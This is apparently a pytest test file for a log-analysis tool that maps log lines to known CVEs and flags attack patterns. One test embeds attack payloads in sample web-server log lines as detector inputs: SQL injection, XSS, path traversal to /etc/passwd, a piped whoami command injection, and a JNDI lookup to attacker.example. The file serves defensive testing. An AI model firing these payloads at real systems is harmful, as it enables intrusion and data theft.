from pathlib import Path

import pytest

from cyberlens.eval import run_eval
from cyberlens.kb import KnowledgeBase, KnowledgeBaseError
from cyberlens.options import PipelineOptions
from cyberlens.pipeline import analyze_text
from cyberlens.report import render_html
from cyberlens.schema import EventType, FindingStatus
from cyberlens.t2_ner import extract_entities
from cyberlens.t3_slots import extract_product_version_slots
from cyberlens.t6_explain import unsupported_claims


def test_no_cve_hallucination():
    result = analyze_text("Apache/2.4.49 (Unix) configured")
    kb = KnowledgeBase()
    for finding in result.findings:
        for c in finding.candidate_cves:
            assert kb.known_cve(c.cve_id)
        allowed = {c.cve_id.upper() for c in finding.candidate_cves}
        assert unsupported_claims(finding.explanation, allowed, set()) == []


def test_auth_failure_normalization():
    result = analyze_text(
        "Aug 11 13:21 sshd[1245]: Failed password for admin from 192.168.1.10 port 55231"
    )
    assert result.events[0].event_type == EventType.AUTHENTICATION_FAILURE
    types = {e.type for e in result.events[0].entities}
    assert "ip" in types
    assert "username" in types
    for e in result.events[0].entities:
        assert result.events[0].raw_text[e.start : e.end] == e.text


def test_apache_path_to_known_cve():
    result = analyze_text("Apache/2.4.49 (Unix) configured -- resuming normal operations")
    ids = [c.cve_id for c in result.findings[0].candidate_cves]
    assert "CVE-2021-41773" in ids or "CVE-2021-42013" in ids
    assert result.findings[0].status in {FindingStatus.CANDIDATE, FindingStatus.CONFIRMED}


def test_unresolved_product_does_not_invent_cve():
    result = analyze_text("cron[8]: (root) CMD (/usr/lib/sysstat/sa1)")
    assert result.findings[0].candidate_cves == []
    assert result.findings[0].selected_candidate is None
    assert result.findings[0].status == FindingStatus.INSUFFICIENT


def test_os_and_version_slots():
    text = "Apache/2.4.49 (Unix) OpenSSL/1.1.1 configured"
    ents = extract_product_version_slots(text, extract_entities(text))
    types = {e.type for e in ents}
    assert "os" in types
    assert "software" in types
    assert "version" in types


def test_reproducibility_hash():
    a = analyze_text("nginx/1.4.0 running on host web01")
    b = analyze_text("nginx/1.4.0 running on host web01")
    assert a.input_sha256 == b.input_sha256
    assert len(a.input_sha256) == 64


def test_html_report_contains_marks():
    result = analyze_text("Failed password for admin from 10.0.0.8 port 22")
    html = render_html(result, "test")
    assert "<mark" in html
    assert "AUTHENTICATION_FAILURE" in html


def test_eval_reports_all_tasks():
    report = run_eval()
    assert "metrics" in report
    for corpus in ("template_test", "real_validation"):
        m = report["metrics"][corpus]
        for key in ("T1_normalization", "T2_ner", "T3_slots", "T4_linking", "T5_ranking", "T6_explanation"):
            assert key in m
    assert report["splits"]["real_validation"]["d1"] >= 1
    assert report["error_taxonomy_real"] is not None


def test_eval_ablation_smoke():
    report = run_eval(ablation=True)
    assert "ablations_real" in report
    assert "baseline" in report["ablations_real"]
    assert "no_linking" in report["ablations_real"]


def test_kb_unavailable_warning(tmp_path: Path):
    empty = tmp_path / "data"
    empty.mkdir()
    result = analyze_text("Apache/2.4.49 configured", data_dir=empty)
    assert any("Vulnerability intelligence unavailable" in w for w in result.warnings)
    assert result.findings[0].candidate_cves == []


def test_kb_missing_raises_on_direct_init(tmp_path: Path):
    with pytest.raises(KnowledgeBaseError):
        KnowledgeBase(tmp_path / "missing")


def test_ner_incomplete_warning():
    # Line mentions nginx but we use a mangled form that may miss software entity in edge cases
    result = analyze_text("nginx/1.4.0 running on host web01")
    assert result.events[0].entities  # should extract nginx
    # Ablation: skip linking should still analyze
    result2 = analyze_text(
        "Apache/2.4.49 configured",
        options=PipelineOptions(skip_linking=True),
    )
    assert result2.events[0].product_links == []


def test_sample_file_offline():
    sample = Path(__file__).resolve().parents[1] / "data" / "samples" / "sample_syslog.txt"
    from cyberlens.pipeline import analyze_file

    result = analyze_file(sample)
    kb = KnowledgeBase()
    assert result.events
    for finding in result.findings:
        for c in finding.candidate_cves:
            assert kb.known_cve(c.cve_id)


def test_real_validation_files_exist():
    real = Path(__file__).resolve().parents[1] / "data" / "datasets" / "real"
    for name in (
        "d1_normalization.jsonl",
        "d2_ner.jsonl",
        "d3_linking.jsonl",
        "d4_ranking.jsonl",
        "d5_faithfulness.jsonl",
    ):
        assert (real / name).exists()


def test_t5_ltr_and_bm25_rankers():
    res_bm25 = analyze_text(
        "Apache/2.4.49 (Unix) configured",
        options=PipelineOptions(ranker="bm25"),
    )
    res_ltr = analyze_text(
        "Apache/2.4.49 (Unix) configured",
        options=PipelineOptions(ranker="ltr"),
    )
    assert res_bm25.findings[0].candidate_cves
    assert res_ltr.findings[0].candidate_cves
    assert res_bm25.model_versions["t5"].startswith("t5-bm25")
    assert res_ltr.model_versions["t5"].startswith("t5-ltr")


def test_webapp_routes(tmp_path: Path):
    from cyberlens.webapp import create_app

    app = create_app(db_path=tmp_path / "runs.db")
    client = app.test_client()

    r_get = client.get("/")
    assert r_get.status_code == 200
    assert b"CyberLens Analyst" in r_get.data

    r_post = client.post("/", data={"log": "Apache/2.4.49 (Unix) configured"})
    assert r_post.status_code == 200
    assert b"CVE-2021-41773" in r_post.data or b"CVE-2021-42013" in r_post.data
    assert r_post.data.count(b"<!doctype html>") + r_post.data.count(b"<!DOCTYPE html>") == 1

    r_api = client.post("/api/analyze", json={"text": "OpenSSL 1.0.1f server banner detected"})
    assert r_api.status_code == 200
    payload = r_api.get_json()
    assert payload["events"]
    assert payload["findings"]


def test_nvd_sync_mapper():
    import importlib.util

    script = Path(__file__).resolve().parents[1] / "scripts" / "sync_nvd_cves.py"
    spec = importlib.util.spec_from_file_location("sync_nvd_cves", script)
    assert spec and spec.loader
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)

    sample_item = {
        "cve": {
            "id": "CVE-2099-0001",
            "descriptions": [{"lang": "en", "value": "Example flaw in Apache 2.4.49"}],
            "metrics": {
                "cvssMetricV31": [{"cvssData": {"baseScore": 8.1, "baseSeverity": "HIGH"}}]
            },
            "weaknesses": [{"description": [{"value": "CWE-22"}]}],
            "configurations": [],
        }
    }
    rec = mod._map_cve(sample_item, "apache_http_server")
    assert rec["cve_id"] == "CVE-2099-0001"
    assert rec["severity"] == "HIGH"
    assert rec["cvss"] == 8.1
    assert rec["cwe"] == "CWE-22"
    assert "2.4.49" in rec["affected_versions"]


def test_t2_version_provenance_and_crf_spans():
    res_auto = analyze_text("Apache/2.4.49 (Unix) configured")
    assert res_auto.model_versions["t2"].startswith("t2-regex")

    res_crf = analyze_text(
        "Apache/2.4.49 (Unix) configured",
        options=PipelineOptions(ner_backend="crf"),
    )
    assert res_crf.model_versions["t2"].startswith("t2-crf")
    types = {e.type for e in res_crf.events[0].entities}
    assert "software" in types
    assert "version" in types


def test_sshd_without_version_emits_no_cve():
    result = analyze_text(
        "Aug 11 13:21 sshd[1245]: Failed password for admin from 192.168.1.10 port 55231"
    )
    ids = [c.cve_id for c in result.findings[0].candidate_cves]
    assert "CVE-2023-38408" not in ids
    assert ids == []
    assert result.findings[0].selected_candidate is None


def test_openssh_version_still_ranks_enumeration_cve():
    result = analyze_text("OpenSSH_7.7 server listening")
    ids = [c.cve_id for c in result.findings[0].candidate_cves]
    assert "CVE-2018-15473" in ids
    assert "CVE-2023-38408" not in ids


def test_url_decoded_attacks_alert_without_cve():
    cases = [
        (
            '203.0.113.10 - - [20/Dec/2026:12:33:10 +0530] "GET /products?id=1\'+OR+\'1\'=\'1 HTTP/1.1" 500 7684 "-" "python-requests/2.31"',
            "sqli",
        ),
        (
            '203.0.113.10 - - [20/Dec/2026:12:33:18 +0530] "GET /products?id=1%27%3B+DROP+TABLE+users-- HTTP/1.1" 500 3463 "-" "python-requests/2.31"',
            "sqli",
        ),
        (
            '203.0.113.22 - - [20/Dec/2026:15:00:15 +0530] "GET /search?q=%3Cimg+src%3Dx+onerror%3Dalert(1)%3E HTTP/1.1" 200 1947 "-" "python-requests/2.31"',
            "xss",
        ),
        (
            '203.0.113.31 - - [20/Dec/2026:12:19:09 +0530] "GET /download?file=..%2F..%2F..%2Fetc%2Fpasswd HTTP/1.1" 200 6081 "-" "python-requests/2.31"',
            "traversal",
        ),
        (
            '203.0.113.57 - - [20/Dec/2026:13:23:14 +0530] "GET /ping?host=127.0.0.1|whoami HTTP/1.1" 200 559 "-" "python-requests/2.31"',
            "command_injection",
        ),
        (
            '203.0.113.88 - - [20/Dec/2026:11:27:40 +0530] "GET / HTTP/1.1" 200 4306 "-" "${jndi:ldap://attacker.example/a}"',
            "jndi",
        ),
    ]
    for line, kind in cases:
        result = analyze_text(line)
        kinds = {a.kind for a in result.events[0].attacks}
        assert kind in kinds, (line, kinds)
        assert result.findings[0].status == FindingStatus.ALERT
        assert result.findings[0].candidate_cves == []
        assert any("Attack pattern detected" in w for w in result.warnings)


def test_benign_search_and_union_path_are_not_sqli():
    benign = [
        '192.0.2.66 - - [20/Dec/2026:09:49:46 +0530] "GET /search?q=select+a+laptop HTTP/1.1" 200 2925 "-" "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"',
        '192.0.2.13 - - [20/Dec/2026:13:27:05 +0530] "GET /blog/union-of-student-clubs HTTP/1.1" 200 953 "-" "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"',
        '192.0.2.17 - - [20/Dec/2026:13:54:18 +0530] "GET /docs/script-writing-guide HTTP/1.1" 200 5006 "-" "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"',
        '192.0.2.51 - - [20/Dec/2026:08:00:37 +0530] "GET /static/app.js HTTP/1.1" 200 2032 "-" "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"',
    ]
    for line in benign:
        result = analyze_text(line)
        assert result.events[0].attacks == [], line


def test_cli_analyze_flags(tmp_path: Path, capsys):
    from cyberlens.cli import main

    sample = tmp_path / "log.txt"
    sample.write_text("Apache/2.4.49 (Unix) configured\n", encoding="utf-8")
    rc = main(["analyze", str(sample), "--ner-backend", "regex", "--ranker", "bm25", "--json"])
    assert rc == 0
    import json

    out = json.loads(capsys.readouterr().out)
    assert out["model_versions"]["t2"].startswith("t2-regex")
    assert out["model_versions"]["t5"].startswith("t5-bm25")
    assert out["findings"][0]["candidate_cves"]


def test_http_protocol_and_user_agent_are_not_server_products():
    line = (
        '192.0.2.51 - - [20/Dec/2026:08:00:37 +0530] "GET /static/app.js HTTP/1.1" '
        '200 2032 "-" "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"'
    )
    result = analyze_text(line)
    event = result.events[0]
    assert event.event_type == EventType.NETWORK_CONNECTION
    mentions = {p.mention.lower() for p in event.product_links}
    assert "http" not in mentions
    assert "mozilla" not in mentions
    assert "nt" not in mentions
    assert all(p.version != "1.1" for p in event.product_links)
    assert not any(
        e.type in {"software", "version", "os"} and e.text.lower() in {"http", "mozilla", "windows", "1.1", "5.0"}
        for e in event.entities
    )
    assert result.findings[0].candidate_cves == []


def test_php_extension_is_not_php_product():
    line = (
        '203.0.113.77 - - [20/Dec/2026:15:12:39 +0530] "GET /wp-login.php HTTP/1.1" '
        '404 3970 "-" "Nikto/2.5.0"'
    )
    result = analyze_text(line)
    ids = [c.cve_id for c in result.findings[0].candidate_cves]
    assert "CVE-2012-1823" not in ids
    assert all((p.product_id or "") != "php" for p in result.events[0].product_links)


def test_unsure_app_line_is_unresolved():
    result = analyze_text("2026-12-20 08:16:45 INFO app: user_id=192 action=view_profile status=success")
    assert result.events[0].event_type == EventType.UNRESOLVED


def test_firewall_invalid_credentials_stays_auth_failure():
    result = analyze_text("firewall: invalid credentials from 172.16.0.4")
    assert result.events[0].event_type == EventType.AUTHENTICATION_FAILURE


def test_dummy_correlation_and_masked_report(capsys):
    from cyberlens.cli import main
    from cyberlens.report import render_html

    sample = Path(__file__).resolve().parents[1] / "data" / "samples" / "dummy_logs.txt"
    from cyberlens.pipeline import analyze_file

    result = analyze_file(sample)
    kinds = {c.kind for c in result.correlations}
    assert "brute_force" in kinds
    assert "port_scan" in kinds
    assert "enumeration" in kinds
    get = next(e for e in result.events if "/static/app.js" in e.raw_text and " 200 " in e.raw_text)
    assert get.event_type != EventType.AUTHENTICATION_FAILURE
    assert all(
        p.product_id != "apache_http_server" or p.version != "1.1"
        for e in result.events
        for p in e.product_links
    )
    html = render_html(result, "dummy")
    assert "Summary" in html
    assert "Correlated activity" in html
    assert "DummyPass123" not in html
    assert "password=********" in html
    assert "benign lines hidden" in html

    rc = main(["analyze", str(sample)])
    assert rc == 0
    out = capsys.readouterr().out
    assert "Summary" in out
    assert "brute_force" in out
    assert "port_scan" in out
    assert "DummyPass123" not in out
    assert "password=********" in out
    assert "GET /static/app.js" not in out
    assert "PWD=/home/ubuntu" in out
    assert "grouped=" in out


